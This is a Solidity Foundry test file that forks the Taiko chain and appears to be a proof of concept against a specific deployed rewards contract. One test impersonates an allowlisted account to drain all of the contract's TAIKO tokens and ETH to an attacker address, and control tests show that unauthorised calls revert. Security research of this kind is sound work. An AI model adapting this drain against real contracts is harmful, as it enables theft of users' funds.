// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IRewards {
    struct Reward { uint8 rewardType; address receiver; uint256 amount; uint256 tokenId; address tokenAddress; }
    struct Job { uint256 topic; uint256 id; Reward[] rewards; }
    function RewardsCrackAndStack(Job[] calldata jobs) external payable;
    function allowedAccounts(address) external view returns (bool);
    function hasSentReward(uint256,uint256) external view returns (bool);
    function owner() external view returns (address);
    function allowAndDisallowAccount(address,bool) external;
}
contract CrackFreshTest is Test {
    address constant REWARDS = 0x12689b6ddE632E69fBAA70d066f86aC9fDd33dd1;
    address constant TAIKO = 0xA9d23408b9bA935c230493c40C73824Df71A0975;
    address constant ALLOWED = 0xe8173A65EA3e407dac743424016bEdc2CD6cA722;
    address constant ATTACKER = 0x000000000000000000000000000000000000bEEF;
    uint256 constant PIN = 15748594;

    function setUp() public { vm.createSelectFork("https://rpc.taiko.xyz", PIN); }
    function _job(uint256 erc20Amt, uint256 ethAmt) internal pure returns (IRewards.Job[] memory jobs) {
        jobs = new IRewards.Job[](1);
        jobs[0].topic = 777001; jobs[0].id = 777002;
        jobs[0].rewards = new IRewards.Reward[](2);
        jobs[0].rewards[0] = IRewards.Reward(2, ATTACKER, erc20Amt, 0, TAIKO);
        jobs[0].rewards[1] = IRewards.Reward(0, ATTACKER, ethAmt, 0, address(0));
    }
    function test_pinned_state_fresh() public {
        emit log_named_uint("block", block.number);
        emit log_named_uint("timestamp", block.timestamp);
        emit log_named_uint("rewards.ETH", REWARDS.balance);
        emit log_named_uint("rewards.TAIKO", IERC20(TAIKO).balanceOf(REWARDS));
        emit log_named_uint("allowed account", IRewards(REWARDS).allowedAccounts(ALLOWED) ? 1 : 0);
        emit log_named_uint("attacker allowed", IRewards(REWARDS).allowedAccounts(ATTACKER) ? 1 : 0);
        assertTrue(IRewards(REWARDS).allowedAccounts(ALLOWED));
        assertFalse(IRewards(REWARDS).allowedAccounts(ATTACKER));
        assertEq(IERC20(TAIKO).balanceOf(REWARDS), 10e18);
        assertEq(REWARDS.balance, 650157696790);
        assertEq(REWARDS.code.length, 5540);
    }
    function test_exploit_drain_rewards_fresh() public {
        uint256 tBefore = IERC20(TAIKO).balanceOf(ATTACKER);
        uint256 eBefore = ATTACKER.balance;
        uint256 rBefore = IERC20(TAIKO).balanceOf(REWARDS);
        uint256 reBefore = REWARDS.balance;
        vm.prank(ALLOWED);
        IRewards(REWARDS).RewardsCrackAndStack(_job(10e18, reBefore));
        assertEq(IERC20(TAIKO).balanceOf(ATTACKER), tBefore + 10e18);
        assertEq(ATTACKER.balance, eBefore + reBefore);
        assertEq(IERC20(TAIKO).balanceOf(REWARDS), 0);
        assertEq(REWARDS.balance, 0);
        assertTrue(IRewards(REWARDS).hasSentReward(777001, 777002));
        emit log_named_uint("attacker TAIKO", IERC20(TAIKO).balanceOf(ATTACKER));
        emit log_named_uint("attacker ETH wei", ATTACKER.balance);
        emit log_named_uint("rewards TAIKO after", IERC20(TAIKO).balanceOf(REWARDS));
        emit log_named_uint("rewards ETH after", REWARDS.balance);
    }
    function test_control_unallowed_reverts_fresh() public {
        IRewards.Job[] memory jobs = _job(10e18, 0);
        vm.prank(ATTACKER);
        vm.expectRevert("Not authorized to call this function.");
        IRewards(REWARDS).RewardsCrackAndStack(jobs);
        assertEq(IERC20(TAIKO).balanceOf(REWARDS), 10e18);
    }
    function test_control_owner_only_allowlist() public {
        vm.prank(ATTACKER);
        vm.expectRevert();
        IRewards(REWARDS).allowAndDisallowAccount(ATTACKER, true);
    }
}
